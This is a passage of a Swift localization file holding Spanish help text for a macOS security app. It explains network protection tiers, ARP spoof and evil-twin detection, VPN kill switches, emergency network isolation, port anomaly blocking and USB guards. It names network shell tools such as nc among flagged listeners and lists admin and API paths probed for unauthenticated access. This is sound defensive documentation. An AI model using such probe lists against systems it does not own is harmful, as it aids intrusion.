// ─────────────────────────────────────────────────────────────────────────────
// Mirrored from the RoamSwitch app source tree — RoamSwitch 2.4.24 (build 264).
// The RoamSwitch app is the source of truth. Do NOT edit this copy: changes here
// are not compiled into the shipping app and are overwritten on the next sync.
// Regenerate with ./scripts/sync-from-roamswitch.sh — see SYNC.md.
// ─────────────────────────────────────────────────────────────────────────────
import Foundation

// Spanish (es) content for `RoamSwitchKnowledgeBase`.
// Translated from the English source (`RoamSwitchKnowledgeBaseContent_en.swift`).
// Every entry id here must also exist in every other
// `RoamSwitchKnowledgeBaseContent_<lang>.swift` file.
extension RoamSwitchKnowledgeBase {
    static func labelsEs() -> MarkdownLabels {
        return MarkdownLabels(
            featuresTitle: "Especificación completa de funciones y arquitectura de RoamSwitch",
            featuresIntro: "Cómo funciona cada función de seguridad de RoamSwitch, con sus valores predeterminados y limitaciones.",
            alertsTitle: "Catálogo de alertas y notificaciones de RoamSwitch",
            alertsIntro: "Cada aviso de notificación, advertencia y ventana de emergencia que muestra RoamSwitch, con su causa, la defensa automática aplicada y las acciones recomendadas paso a paso.",
            settingsTitle: "Guía de ajustes y funcionamiento de RoamSwitch",
            settingsIntro: "Instrucciones paso a paso para cada ajuste, interruptor, lista de permitidos y política de RoamSwitch.",
            troubleshootingTitle: "Solución de problemas y preguntas frecuentes de RoamSwitch",
            troubleshootingIntro: "Respuestas oficiales sobre preguntas frecuentes, permisos y aprobaciones, instalación de Homebrew / ClamAV / blueutil, falsos positivos y el diseño de privacidad.",
            summary: "Resumen",
            overview: "Descripción general",
            detailsHeading: "Detalles y causas",
            adviceHeading: "Qué hacer",
            recommendation: "Recomendación",
            bestPractice: "Práctica recomendada",
            advice: "Consejo"
        )
    }

    static func contentEs() -> [LocalizedEntry] {
        var list: [LocalizedEntry] = []
        list.append(contentsOf: featuresEsNetwork())
        list.append(contentsOf: featuresEsMalware())
        list.append(contentsOf: featuresEsAudit())
        list.append(contentsOf: alertsEsNetwork())
        list.append(contentsOf: alertsEsMalware())
        list.append(contentsOf: settingsEs())
        list.append(contentsOf: troubleshootingEsSetup())
        list.append(contentsOf: troubleshootingEsOperation())
        return list
    }

    // MARK: - Features: network & devices

    private static func featuresEsNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_network_autoswitch",
                title: "Cambio automático de seguridad de red y filtro de paquetes PF (3 niveles)",
                summary: "Compara la dirección MAC de la puerta de enlace de la red actual con tus redes registradas y aplica automáticamente el nivel de protección de esa red. Las redes no registradas reciben el nivel de Protección predeterminada fuera de casa (inicialmente Bloqueo máximo). Disponible en la edición gratuita.",
                details: """
                • 🟢 De confianza (Abierta - Desbloqueada): por ejemplo en casa. Cortafuegos desactivado; se permiten los servicios compartidos (SSH / SMB / Compartir pantalla) y AirDrop.
                • 🟡 Protección estándar (Cortafuegos y sigilo): por ejemplo en el trabajo o al compartir internet. El firewall de macOS bloquea todas las conexiones entrantes y se activa el modo sigiloso. No responde a los ping (solicitudes de eco ICMP) desde fuera, salvo por el túnel de Tailscale. A diferencia del bloqueo máximo, Compartir archivos, Compartir pantalla y Sesión remota (SSH) siguen activos, pero ningún otro equipo puede usarlos. Ponga una red en 🟢 De confianza si quiere aceptar conexiones o responder a ping en ella.
                • 🔴 Bloqueo máximo (Compartir bloqueado y AirDrop desactivados): cafeterías, Wi-Fi público, redes no registradas. Se bloquea todo el tráfico entrante, se rechazan las conexiones entrantes a Compartir archivos y Compartir pantalla (los servicios siguen activos) y se desactiva AirDrop. No responde a los ping (solicitudes de eco ICMP) desde fuera, salvo por el túnel de Tailscale. La sesión remota (SSH) sigue activa; el cortafuegos rechaza las conexiones desde otros equipos.
                • Cómo decide: al cambiar de red, se lee la dirección MAC de la puerta de enlace y se compara con las redes registradas. Los eventos de ruta que no cambian la puerta de enlace (renovación DHCP, itinerancia Wi-Fi) no provocan una reevaluación completa.
                • Internamente: el asistente privilegiado `RoamSwitchHelper` (mediante XPC) gestiona un ancla `pfctl` dedicada, por lo que los paquetes se descartan a nivel de kernel.
                • Anulación manual: desde Anulación manual puedes elegir, por nivel, Hasta la desconexión (Recomendado), Durante 1 hora, Durante 4 horas, o Hasta que se desactive manualmente (consulta set_manual_override).
                • Reducción según el estado de este Mac (Pro, activada por defecto): incluso en una red registrada como «De confianza (Abierta)», el nivel se mantiene en «Protección estándar» mientras haya un indicio de compromiso de este Mac registrado. Un indicio es un registro de gravedad high o superior de ransomware (archivos señuelo, entropía), de la amenaza en ejecución ligada a XProtect, de honeytokens de credenciales, de credenciales del navegador, de shells inversas, del registrador de ejecución de procesos o de entradas de inicio automático (LaunchAgent/Daemon, archivos de inicio del shell, etc.), ocurrido en las últimas 6 horas (la ventana se ajusta de 1 a 72 horas con `defaults write com.tetsuharu.RoamSwitch RoamSwitch.DevicePosture.WindowHours -int N`). Un registro que una persona cerró con «liberar» o «permitir» no cuenta. Tampoco cuentan los registros de ARP, de ajustes de red, de fuerza bruta SSH, de anomalía de puertos ni de ClickFix, porque no son un compromiso de este Mac. El nivel solo baja hasta «Protección estándar», nunca a bloqueo máximo; una anulación manual y un Air-Gap no se modifican. Se revisa cada minuto y cada vez que se añade un registro, y se avisa una vez al bajar y otra al restablecer. «Comprobado (restaurar confianza)» en el menú ignora todos los indicios anteriores a ese momento y restablece el nivel de inmediato. Se desactiva con «Mantener las redes de confianza en «Protección estándar» si hay indicios de compromiso (Pro)» en el menú.
                • Aviso del cambio: cuando cambia el nivel de protección (fijado a mano, bloqueo máximo incluido), una notificación indica el nivel anterior y el nuevo y el motivo (a mano, red registrada, red no registrada, sin red), y queda en el historial de notificaciones. Volver a aplicar el mismo nivel, y el primer nivel tras el inicio, no generan ninguna. La reducción y la vuelta según el estado de este Mac tienen su propia notificación, arriba.
                """,
                recommendation: "Registra tu casa y otras oficinas seguras mediante «Registrar red actual», y deja que el Bloqueo máximo se aplique automáticamente en cualquier otro lugar."
            ),
            LocalizedEntry(
                id: "feat_network_history_guard",
                title: "Aprendizaje del historial de red y detección de gemelo malvado (Wi-Fi similar) (Pro)",
                summary: "Aprende, solo en este Mac, qué direcciones MAC de puerta de enlace ha usado cada SSID Wi-Fi, y advierte de un posible gemelo malvado (punto de acceso falso) cuando te unes a un SSID desconocido cuyo nombre se parece sospechosamente a una red usada antes.",
                details: """
                • Qué se aprende: para cada SSID, las direcciones MAC de puerta de enlace observadas (hasta 8 por SSID, para Wi-Fi en malla), guardadas en `~/Library/Application Support/RoamSwitch/network_history.json`. Hasta 200 SSID, eliminando primero el más antiguo. No se envía nada fuera del dispositivo.
                • Prueba de similitud: distancia de edición (Levenshtein) sin distinguir mayúsculas de minúsculas. Los nombres de menos de 6 caracteres quedan exentos, y la distancia permitida crece lentamente con la longitud (1 a 2 caracteres), de modo que SSID genéricos habituales como «ASUS» o «TP-Link_5G» que coincidan por azar nunca activan esto.
                • Control de falsos positivos: el mismo hardware de puerta de enlace que difunde un segundo SSID (red de invitados, router renombrado) no se señala. Un SSID conocido observado con una nueva MAC de puerta de enlace (router sustituido) se registra pero nunca alerta por sí solo.
                • Mientras se detecta suplantación ARP, se omite la observación para que la MAC de un atacante nunca se aprenda como legítima.
                • El aviso es una alerta en tiempo real, enviada en Pro. El historial aprendido está disponible mediante la herramienta MCP `get_network_history`.
                • macOS no da el nombre de la red Wi-Fi (SSID) a una app sin el permiso de Localización. Sin el nombre, no funciona la detección de puntos de acceso falsos con nombre parecido. El menú muestra «conectado (nombre no disponible)» y el tipo de cifrado se comprueba igualmente sin el nombre. El elemento del menú explica el motivo y, si lo desea, permite solicitar el permiso de Localización (RoamSwitch no lee la ubicación del Mac).
                """,
                recommendation: "Si recibes este aviso, no introduzcas credenciales en ese Wi-Fi y verifica el nombre y la ubicación reales de la red. Un túnel VPN (feat_vpn_tunnel) es la contramedida más fiable."
            ),
            LocalizedEntry(
                id: "feat_arp_spoof_guard",
                title: "Detección de suplantación ARP (suplantación de red) y bloqueo automático (Pro)",
                summary: "Detecta la suplantación ARP, en la que un atacante en la misma red se hace pasar por el router para espiar o manipular el tráfico (ataque de intermediario). En redes con Bloqueo máximo corta la red de inmediato; en otros niveles solo notifica y deja la decisión en tus manos.",
                details: """
                • Detección: la IP de la puerta de enlace predeterminada se mantiene igual mientras su dirección MAC cambia de repente. Además de los eventos de cambio de red, un sondeo dedicado cada 15 segundos detecta también ataques que comienzan a mitad de sesión.
                • Respuesta: en una red con Bloqueo máximo, contención Air-Gap inmediata (feat_airgap_containment). En redes De confianza o Equilibradas, solo notificación, y puedes activar la contención desde «Monitor de puertos y dispositivos» con «Suplantación ARP detectada: cortar toda la red ahora». Esto evita activaciones falsas por reinicios de router o itinerancia en malla, y evita que un único paquete ARP falsificado se use como arma para provocar un corte autoinfligido.
                • Predeterminado: la opción de menú «Bloqueo automático al detectar suplantación ARP (suplantación de red) (Pro)» se activa automáticamente al activar por primera vez una licencia Pro (set_pro_default_guards).
                • Papel: esta es la respuesta posterior al hecho. La prevención corre a cargo de la fijación ARP/NDP de la puerta de enlace (feat_gateway_arp_lock) y el túnel VPN (feat_vpn_tunnel).
                • Los incidentes se registran en la cronología de incidentes (feat_containment_incident_timeline) como MITRE ATT&CK T1557.
                """,
                recommendation: "Mantenla activada. Para una protección MITM más fuerte, añade el túnel VPN; para prevención sin infraestructura adicional, añade la fijación ARP/NDP de la puerta de enlace."
            ),
            LocalizedEntry(
                id: "feat_gateway_arp_lock",
                title: "Fijación ARP/NDP de la puerta de enlace (Preventivo) (Pro)",
                summary: "Al unirte a una red no confiable, fija las direcciones MAC de la puerta de enlace, el router IPv6 y cualquier servidor DNS del enlace local como entradas estáticas de la caché de vecinos, evitando los ataques de intermediario por suplantación ARP/NDP antes de que empiecen. Desactivado por defecto.",
                details: """
                • Activación: «Monitor de puertos y dispositivos» → «Fijar ARP/NDP de la puerta de enlace en redes no confiables (preventivo) (Pro)».
                • Funcionamiento: al conectar, se leen las direcciones MAC actuales y el asistente las fija como entradas permanentes con `arp -s` / `ndp -s`. El kernel ignora después las respuestas ARP falsificadas y los anuncios de vecinos para esas IP.
                • Alcance: solo esos tres tipos de entradas. No se fija nada en redes De confianza (abiertas), por lo que un reinicio del router doméstico nunca interrumpe la conexión. Las fijaciones se borran y se recrean en cada cambio de red.
                • Limitación (confianza en el primer uso): se confía en la primera MAC observada, así que un atacante ya presente antes de tu conexión podría lograr que se fijara su propia MAC. Si no puedes aceptar esa suposición, usa el túnel VPN.
                • Se refleja en el punto «Fijación ARP de la puerta de enlace (defensa preventiva contra MITM)» de la auditoría de seguridad del Mac.
                """,
                recommendation: "Una buena defensa MITM ligera cuando una VPN no es práctica. Puede combinarse con el túnel VPN (la VPN es la defensa principal, esto un complemento)."
            ),
            LocalizedEntry(
                id: "feat_vpn_tunnel",
                title: "Túnel VPN (WireGuard / Tailscale, con interruptor de corte) (Pro)",
                summary: "Establece automáticamente un túnel cifrado en redes no confiables para que los ataques de intermediario solo vean texto cifrado. Elige WireGuard (archivo de configuración) o Tailscale (nodo de salida) como backend. No depende de la integridad de la capa 2 (ARP/NDP), lo que lo convierte en la defensa anti-MITM principal. No requiere permiso de Network Extension.",
                details: """
                • Backend: «Monitor de puertos y dispositivos» → «Túnel VPN (anti-MITM en redes no confiables) (Pro)» → «Backend», luego elige WireGuard o Tailscale. Solo funciona el backend seleccionado.
                • WireGuard: requiere `wireguard-tools` de Homebrew (`brew install wireguard-tools`). Importa una configuración con «Importar configuración WireGuard (.conf)…». Tú proporcionas la configuración (Mullvad, IVPN, Proton VPN, tu propio servidor, tu empleador); RoamSwitch no proporciona servidores VPN.
                • Interruptor de corte de WireGuard: pf aplica «block drop all» con excepciones solo para lo, la interfaz del túnel, el intercambio UDP con el punto final, DHCP e ICMP. Nada se filtra en texto claro mientras el túnel está caído.
                • `DNS` en el archivo de configuración: si está definido, se usa ese DNS mientras la VPN está conectada y no el DNS seguro de la protección contra amenazas DNS. Al desconectar, el DNS vuelve automáticamente a lo que indica su configuración de la protección contra amenazas DNS. Con una configuración sin `DNS`, se sigue usando el DNS seguro.
                • Tailscale: para quienes ya usan Tailscale. RoamSwitch no lo instala ni inicia sesión; lee `tailscale status` y ejecuta `tailscale set --exit-node=<nodo>`. Se requiere un nodo de salida (todo el tráfico pasa por él). Un nodo de salida sin conexión se muestra en la línea de estado. Si se detiene mientras está en uso, se le avisa una vez y la VPN no se desconecta. Si se retiró por estar sin conexión, RoamSwitch se reconecta automáticamente cuando vuelve a estar en línea.
                • Solo se puede usar la CLI de Tailscale de Homebrew: `brew install tailscale` → `sudo tailscaled install-system-daemon` → `sudo tailscale up`. Las apps de Tailscale (la versión de la App Store y la app del sitio de Tailscale) no pueden controlarse con `tailscale set` desde fuera de la app; en ese caso, elige el nodo de salida en la app de Tailscale y RoamSwitch se encarga solo de mostrar el estado y del interruptor de corte.
                • Interruptor de corte de Tailscale (desactivado por defecto, opcional): pf deja pasar solo lo, el utun de Tailscale, el CGNAT 100.64.0.0/10, DNS, STUN 3478, 41641, TCP 443 a cualquier destino (también lo usa DERP), DHCP e ICMP. Menos estricto que el de WireGuard («difícil de filtrar» en vez de totalmente estanco), y en algunas redes puede interferir con la conectividad propia de Tailscale, por eso es opcional. HTTPS y DNS no se bloquean y pueden salir fuera de la VPN. Si usa su propio servidor Headscale, haga que escuche en el puerto 443. Con otro puerto, Tailscale ya no podrá conectarse si se reinicia mientras el kill switch está activo. En ese caso, elija «Desconectar» y vuelva a conectarse.
                • Automático: el túnel/nodo de salida se activa en redes no confiables y se desactiva en las confiables. Tras elegir «Desconectar», WireGuard sigue detenido hasta que cambie de red o elija «Conectar ahora». Si la licencia deja de ser válida, el túnel y el interruptor de corte se desactivan, con una notificación, cuando cambia de red o elige «Desconectar». Al desactivar la licencia, la VPN que conectó RoamSwitch y su interruptor de corte se desactivan de inmediato.
                """,
                recommendation: "La protección más eficaz si usas a menudo Wi-Fi público. Usuarios de Tailscale: instala la CLI y elige el backend Tailscale más un nodo de salida. Si no, `brew install wireguard-tools` con el archivo `.conf` de tu proveedor VPN es la vía más sencilla."
            ),
            LocalizedEntry(
                id: "feat_airgap_containment",
                title: "Contención de emergencia Air-Gap (corte total de red, desactivación de Wi-Fi, restauración automática de seguridad)",
                summary: "La contención de emergencia compartida usada al detectar una amenaza grave (ransomware, hallazgo de malware por XProtect, suplantación ARP, ClickFix). Bloquea todo el tráfico entrante y saliente. También corta las conexiones que ya estaban abiertas. Con disparadores de baja confianza (como ClickFix), la red vuelve automáticamente en un máximo de 10 minutos, incluso tras un fallo o reinicio. Los disparadores de alta confianza (un archivo señuelo de ransomware, un hallazgo de XProtect, suplantación ARP en una red de Bloqueo máximo, contención ARP iniciada con «Cortar toda la red ahora» desde el aviso de suplantación) nunca se reabren por sí solos: tras hasta 1 hora de corte total pasan a un modo degradado que sigue bloqueando las nuevas conexiones salientes.",
                details: """
                • Cómo: el asistente privilegiado carga pf con «block drop all» (excepto loopback) y lo vuelve a leer para confirmarlo. También se corta el tráfico saliente, lo que impide la exfiltración de claves o datos a un servidor C2. Si la aplicación falla, se reintenta hasta 3 veces (8 segundos de tiempo de espera cada vez); si sigue fallando, muestra «Falló el corte automático de red» y te pide desconectar manualmente. Nunca afirma un aislamiento que no sea real.
                • Desactivación de Wi-Fi: pf solo descarta paquetes mientras el adaptador sigue asociado, así que la contención por suplantación ARP, ransomware y XProtect también desactiva el propio Wi-Fi mediante `networksetup` (activado por defecto; ajuste interno `RoamSwitch.AirGapAutoWiFiKillEnabled`). La contención por ClickFix no desactiva el Wi-Fi.
                • Liberación: liberar desde la ventana de emergencia o la notificación elimina el bloqueo de pf y reactiva el Wi-Fi. El elemento de la barra de menús «Levantar aislamiento Air-Gap» está siempre disponible, también en la versión gratuita y aunque una licencia Pro caduque en mitad del incidente. Los avisos sobre el estado del aislamiento (iniciado, degradado, levantado, fallido) también llegan a los usuarios gratuitos; las alertas de detección siguen siendo Pro.
                • Red de seguridad: si nadie lo libera (también tras un fallo de la app o un reinicio del Mac), un temporizador del lado del asistente actúa según la confianza del disparador. Confianza baja (ClickFix, heurísticas genéricas, un Air-Gap manual simple sin aviso): el Air-Gap se libera a la fuerza tras 10 minutos y se restaura el Wi-Fi. Confianza alta (archivo señuelo de ransomware, hallazgo de XProtect, suplantación ARP en una red de Bloqueo máximo, contención ARP iniciada con «Cortar toda la red ahora» desde el aviso de suplantación): Air-Gap total durante hasta 1 hora y después un modo degradado. En el modo degradado siguen bloqueadas las nuevas conexiones salientes (salvo DHCP), pero el Wi-Fi vuelve a activarse para que puedas ver en qué red estás; nunca se abre por temporizador. El aislamiento por un archivo señuelo de ransomware o un hallazgo de XProtect sigue hasta que lo liberas. El aislamiento por suplantación ARP termina cuando lo liberas o una nueva comprobación verifica que la causa ha desaparecido. La nueva comprobación empieza unos 10 minutos después del corte total y, si se verifica que la causa ha desaparecido, levanta el aislamiento sin esperar al límite de 1 hora (como la edición de Linux); mientras la radio Wi-Fi está apagada no se puede leer la caché ARP, así que se comprueba cuando el modo degradado la vuelve a encender. En la contención ARP, la nueva comprobación lee la caché ARP (solo mientras falta la entrada de la puerta de enlace, antes envía una solicitud ARP en el enlace, que el aislamiento no bloquea porque no es tráfico IP) y da la causa por resuelta solo si la MAC de confianza de la puerta de enlace aparece en 3 comprobaciones consecutivas durante al menos 60 segundos (otra MAC, una entrada ausente o incompleta, una MAC duplicada o una caché ilegible reinician el recuento). Las conexiones ya abiertas se cortan al activarse el Air-Gap y de nuevo al pasar al modo degradado.
                • Puerta de arranque: justo después de arrancar, hasta que la app aplica su política, está vigente una puerta pf de denegación predeterminada; se libera sola tras 90 segundos como máximo.
                """,
                recommendation: "Cuando se active la contención, lee primero la notificación, cierra las apps sospechosas y ejecuta un análisis antes de liberarla. Si sabes que es un falso positivo, libérala de inmediato."
            ),
            LocalizedEntry(
                id: "feat_port_anomaly_guard",
                title: "Bloqueo automático de puertos de escucha desconocidos y aislamiento de servidores de desarrollo (Pro)",
                summary: "Supervisa cada puerto TCP en escucha y, cuando un ejecutable que antes no estaba expuesto empieza de repente a escuchar en 0.0.0.0, bloquea el acceso a ese puerto desde la LAN. Los servidores de desarrollo y de IA local también pueden aislarse a 127.0.0.1 con un clic.",
                details: """
                • Supervisión: los puertos en escucha se analizan cada 2 segundos (cada 5 segundos cuando libproc no devuelve nada y el análisis recurre a lsof). La identidad es la ruta del ejecutable, así que una app conocida que simplemente cambia de número de puerto no lo activa. El estado justo después de activarlo se captura como línea base.
                • Bloqueo automático: cuando un ejecutable desconocido empieza a exponer un puerto, pf bloquea solo el acceso externo (el propio Mac y localhost pueden seguir usándolo). Esto detecta una puerta trasera plantada por un exploit de día cero sin conocer la familia de malware.
                • Excluidos: los demonios del sistema firmados por Apple bajo `/System/Library` o `/usr/libexec` (por ejemplo rapportd, necesario para Handoff, AirPlay, AirDrop). Las herramientas de propósito general bajo `/usr/bin`, como `/usr/bin/python3` o `/usr/bin/nc`, sí se señalan.
                • Servicios peligrosos: identifica servicios que suelen exponerse sin autenticación, como Redis (6379), MongoDB (27017), Memcached (11211), Elasticsearch (9200), VNC (5900), y servidores de IA local como Ollama (11434), LM Studio (1234), Gradio (7860) y vLLM (8000).
                • Aislamiento de servidores de desarrollo: abre el puerto desde «Puertos expuestos públicamente» y elige «🛡️ Auditoría de seguridad del puerto…» → «Aislar puerto» para restringirlo a 127.0.0.1 (Pro).
                • Falsos positivos: permite de forma permanente con el botón «Permitir» de la notificación o desde la pantalla de auditoría de puertos. Desactivar esta protección (o una licencia caducada) libera todos los bloqueos que creó.
                • Retirada automática: Cuando se ve dos veces seguidas que un puerto bloqueado automáticamente escucha solo en 127.0.0.1 (solo esta máquina), el bloqueo se retira automáticamente y queda registrado en el historial de notificaciones. Si se expone de nuevo a la red, se bloquea otra vez. Un puerto bloqueado a mano nunca se retira.
                • Predeterminado: se activa automáticamente al activar Pro por primera vez. El historial de incidentes está disponible mediante la herramienta MCP `get_port_anomaly_incidents`.
                """,
                recommendation: "Vincula tus servidores de desarrollo y LLM locales a `127.0.0.1` (por ejemplo `OLLAMA_HOST=127.0.0.1 ollama serve`, `npm run dev -- -H 127.0.0.1`)."
            ),
            LocalizedEntry(
                id: "feat_active_vuln_scan",
                title: "Verificación activa de vulnerabilidades — desactivada por defecto",
                summary: "Para los servicios detectados en este propio Mac (127.0.0.1), comprueba con sondas mínimas de solo lectura si realmente responden sin autenticación. Desactivada por defecto; requiere activación explícita y confirmación en cada ejecución.",
                details: """
                • Activación: «Monitor de puertos y dispositivos» → «Verificación activa de vulnerabilidades». Esto solo desbloquea el botón «Ejecutar verificación activa» en la pantalla de auditoría de puertos; no envía nada por sí sola, y cada ejecución pregunta primero «¿Enviar la solicitud de verificación?».
                • Solo hacia 127.0.0.1: nunca se envía nada a otro host.
                • Acceso sin autenticación: sondas únicas, de tiempo de espera corto y no destructivas hacia Redis (PING), Memcached (stats) y MongoDB (listDatabases).
                • Servidores de desarrollo genéricos: comprueba configuración incorrecta de CORS (Origin reflejado con credenciales), recorrido de rutas, redirecciones abiertas, XSS reflejado (se envía por GET una cadena inofensiva sin script para ver si se escribe en la página sin escapar) y SSRF (un servidor que solicita una URL que se le pasa, incluso una que apunta a un puerto de escucha propio de esta máquina).
                • Coincidencia con CVE conocidas: para Redis / Memcached accesibles sin autenticación, se lee la versión con una consulta no destructiva y se compara con rangos de versión de CVE conocidas. No se envían cargas útiles de explotación.
                • Para los puertos de los servidores de desarrollo (127.0.0.1), también comprueba si alguna página de administración o API responde sin iniciar sesión (sonda webvuln-unauth-admin). Sin cookie ni credenciales, envía un GET a cada una de 7 rutas fijas (/admin, /api/admin, /api/users, /api/v1/users, /api/v1/user, /actuator/env, /swagger-ui/index.html) y solo informa cuando la respuesta es 200 y contiene datos (una matriz JSON no vacía, un objeto JSON que no es un error, una página HTML con una tabla de usuarios o Swagger UI). No se informa de una página de inicio de sesión, una redirección, una carcasa SPA ni de {"error":"unauthorized"}. Nunca intenta iniciar sesión, nunca adivina y nunca hace fuzzing. Los efectos secundarios declarados son rastros en los registros del destino y un número de solicitudes. Sirve para encontrar aplicaciones que solo ocultan un menú en el navegador y no comprueban la autorización en el servidor.
                • También disponible como la herramienta MCP `run_active_vuln_scan` (sus sondas van únicamente hacia localhost).
                • En el resultado de la herramienta MCP, un hallazgo cuya comprobación se juzgó sin problema en una ejecución anterior lleva `previouslySafeAt` (la hora de esa ejecución). No demuestra que se haya revertido una corrección, porque otro programa en el mismo puerto se ve igual.
                """,
                recommendation: "Actívala solo cuando quieras confirmar si Redis, Docker, un LLM local o similar que se ejecuta en tu propio Mac es realmente accesible sin autenticación."
            ),
            LocalizedEntry(
                id: "feat_nmap_nse",
                title: "Escaneo complementario nmap NSE (capa adicional para la Verificación activa de vulnerabilidades)",
                summary: "Cuando también está activada la «Verificación activa de vulnerabilidades», ejecuta los scripts NSE de la categoría «safe» del nmap instalado en el sistema contra los puertos expuestos para añadir cobertura de protocolos que las propias comprobaciones de este producto no tienen (claves de host SSH, banners SMTP, etc.). El resultado es el propio juicio de nmap, no reverificado de forma independiente por este producto.",
                details: """
                • Incluido automáticamente: se ejecuta automáticamente siempre que «Verificación activa de vulnerabilidades» (comprobación activa de accesibilidad) esté activada; no existe un interruptor independiente para ello. nmap nunca se instala automáticamente: esto solo tiene efecto si ya está instalado en el sistema (por ejemplo, mediante Homebrew); en caso contrario, no hace nada.
                • Selección de scripts: `safe and not broadcast and not external`. La categoría «safe» por sí sola no es suficiente: los scripts `broadcast` consultan toda la LAN mediante multidifusión/difusión, no solo el host objetivo, y los scripts `external` (por ejemplo, `vulners.nse`) envían realmente el servicio/versión detectados a un tercero como vulners.com. Ambos contradicen el principio de diseño de este producto de tocar únicamente 127.0.0.1 y nunca ningún otro host ni servidor externo, por lo que se excluyen.
                • Tiempo de espera: 15 segundos por script (`--script-timeout 15s`). Algunos scripts «safe» pueden ejecutarse indefinidamente contra API HTTP no estándar, privando de resultados a otros puertos sin este límite.
                • Alcance: los mismos puertos ya confirmados como abiertos que usa el propia «Verificación activa de vulnerabilidades».
                """,
                recommendation: "Trate los hallazgos de nmap como información de referencia: revise el contenido y actúe solo si es realmente relevante."
            ),
            LocalizedEntry(
                id: "feat_usb_keyboard_guard",
                title: "Protección física del puerto contra USB no autorizado / BadUSB (Aprobación de teclado y análisis del ritmo de pulsaciones) (Pro)",
                summary: "Cuando se conecta un teclado USB desconocido o un cable modificado (Rubber Ducky, O.MG Cable, Flipper Zero y similares), se bloquean sus pulsaciones hasta que lo apruebes, evitando la inyección automatizada de comandos. También analiza los intervalos de pulsación y avisa cuando parecen guionizados.",
                details: """
                • Detección: IOHIDManager detecta nuevos teclados en tiempo real. El teclado integrado se confía automáticamente.
                • Bloqueo: el dispositivo no aprobado se toma de forma exclusiva (captura de IOHIDDevice), de modo que solo las pulsaciones de ese dispositivo dejan de llegar al sistema; los demás teclados siguen funcionando. Solo si la captura falla se recurre a un bloqueo mediante CGEventTap, que usa el permiso de Accesibilidad.
                • Aprobación: una ventana en primer plano ofrece «Confiar y permitir» o «Rechazar y mantener bloqueado». Los teclados permitidos se añaden a la lista de permitidos.
                • Análisis del ritmo de pulsaciones: mientras está bloqueado, se siguen midiendo los intervalos de pulsación del dispositivo. Tras al menos 5 intervalos, una media de 12 ms o menos, o de 45 ms o menos con una uniformidad muy alta (coeficiente de variación de 0,35 o menos), genera un aviso de «muestra indicios de escritura guionizada». Esto capta una velocidad y regularidad mecánicas que ningún humano produce, solo como evidencia adicional; no cambia la decisión de bloqueo.
                • Desactivada por defecto. Actívala con «Monitor de puertos y dispositivos» → «Protección física del puerto contra USB no autorizado / BadUSB (Pro)»; gestiona la lista de permitidos en «Ajustes de protección USB / BadUSB…». Al activarla, macOS pide el permiso de Monitorización de entrada. Sin él, no se detecta un teclado recién conectado.
                """,
                recommendation: "Si usas teclados externos, registra solo los que hayas conectado tú mismo con «Confiar y permitir». Rechaza y desconecta siempre un dispositivo que active el aviso de escritura guionizada."
            ),
            LocalizedEntry(
                id: "feat_usb_storage_guard",
                title: "Bloqueo automático de almacenamiento USB no autorizado y análisis automático con ClamAV (Pro)",
                summary: "Una unidad USB o disco externo que no esté en la lista de permitidos no se monta hasta que respondas si quieres permitirlo o expulsarlo (si la extensión del sistema no está en ejecución, se monta como solo lectura). Los dispositivos permitidos se pueden usar con el permiso configurado desde que se conectan, y se analizan con ClamAV en segundo plano.",
                details: """
                • Supervisión: DiskArbitration detecta al instante los montajes de volúmenes externos/extraíbles.
                • Dispositivos no registrados: un diálogo ofrece «Permitir lectura y escritura», «Permitir como solo lectura» o «Expulsar». El dispositivo no se monta hasta que respondas (si la extensión del sistema no está en ejecución, se vuelve a montar como solo lectura). Expulsar desmonta y expulsa de inmediato.
                • Dispositivos permitidos: el permiso de la lista de permitidos (Solo lectura / Lectura y escritura) se aplica en cuanto se conecta el dispositivo, y el análisis de ClamAV se ejecuta en segundo plano mientras sigue utilizable. Solo un dispositivo cuya identidad de hardware difiere de la permitida se mantiene en solo lectura hasta que termina el análisis.
                • Infección: si se encuentra malware, el volumen se expulsa automáticamente y se envía una alerta urgente.
                • Unidades reformateadas: si cambia el UUID del volumen pero coincide la identidad del hardware, incluido el número de serie, se conserva la aprobación (el ID de fabricante/producto por sí solo nunca cuenta como coincidencia).
                • Alcance: cubre la exfiltración de datos y las cargas maliciosas mediante almacenamiento. Los dispositivos BadUSB de tipo HID que se hacen pasar por teclados los gestiona feat_usb_keyboard_guard.
                """,
                recommendation: "Añade a la lista de permitidos solo las unidades USB que uses para trabajar, y prefiere el permiso Solo lectura en los Mac que manejan datos sensibles."
            ),
            LocalizedEntry(
                id: "feat_bluetooth_guard",
                title: "Desactivación automática de Bluetooth en redes no confiables (Pro)",
                summary: "Al unirte a una red fuera de casa donde se aplica el Bloqueo máximo, el Bluetooth se desactiva automáticamente para reducir la exposición a emparejamientos no solicitados y ataques BLE, y se restaura al volver a una red de confianza.",
                details: """
                • Herramienta: macOS no ofrece una API pública para alternar la alimentación del Bluetooth, así que RoamSwitch usa la herramienta de código abierto de Homebrew `blueutil` (`brew install blueutil`). Si falta, el menú muestra instrucciones de instalación.
                • Restauración: el Bluetooth vuelve a activarse en una red de confianza solo si estaba activo justo antes de que RoamSwitch lo desactivara; una elección que hayas hecho tú mismo fuera de casa no se anula.
                • Desactivada por defecto: mucha gente usa AirPods y similares en cafeterías, así que cortar el audio en silencio no sería bien recibido. Opcional.
                • Si más adelante no se encuentra blueutil, la protección no hace nada. El menú muestra «no se encuentra blueutil, así que está detenida» y se envía una notificación.
                """,
                recommendation: "Si no usas accesorios Bluetooth fuera de casa, actívala para evitar el rastreo por radio y los emparejamientos no solicitados."
            ),
            LocalizedEntry(
                id: "feat_beacon_periodicity_watch",
                title: "Detección de conexiones periódicas (Pro, desactivada por defecto)",
                summary: "Avisa cuando un programa de este Mac abre una y otra vez conexiones nuevas al mismo destino a intervalos casi regulares. Las comprobaciones de actualizaciones y los clientes de sincronización lo hacen, y también el malware que llama a su servidor con un temporizador, así que el aviso solo dice que las conexiones son periódicas y no bloquea nada. Solo Pro, desactivada por defecto.",
                details: """
                • Cómo abrirla: elemento de menú «Detección de conexiones periódicas (Pro)». Está desactivada por defecto, incluso con Pro. Funciona sobre la extensión de red de RoamSwitch (la misma de la protección de enlaces); sin la extensión aprobada no hace nada (`get_guard_status` la muestra desactivada, con `system_extension_not_approved` o `system_extension_not_active`).
